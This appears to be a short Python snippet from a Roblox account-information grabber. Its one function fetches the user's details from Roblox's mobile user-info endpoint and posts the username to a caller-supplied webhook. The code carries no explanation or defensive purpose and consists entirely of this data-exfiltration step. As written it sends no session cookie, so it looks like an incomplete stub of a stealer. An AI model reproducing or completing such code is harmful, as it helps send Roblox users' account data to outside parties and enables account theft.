import requests


def report(webhook):
    info = requests.get("https://www.roblox.com/mobileapi/userinfo").json()
    requests.post(webhook, json={"user": info.get("UserName")})
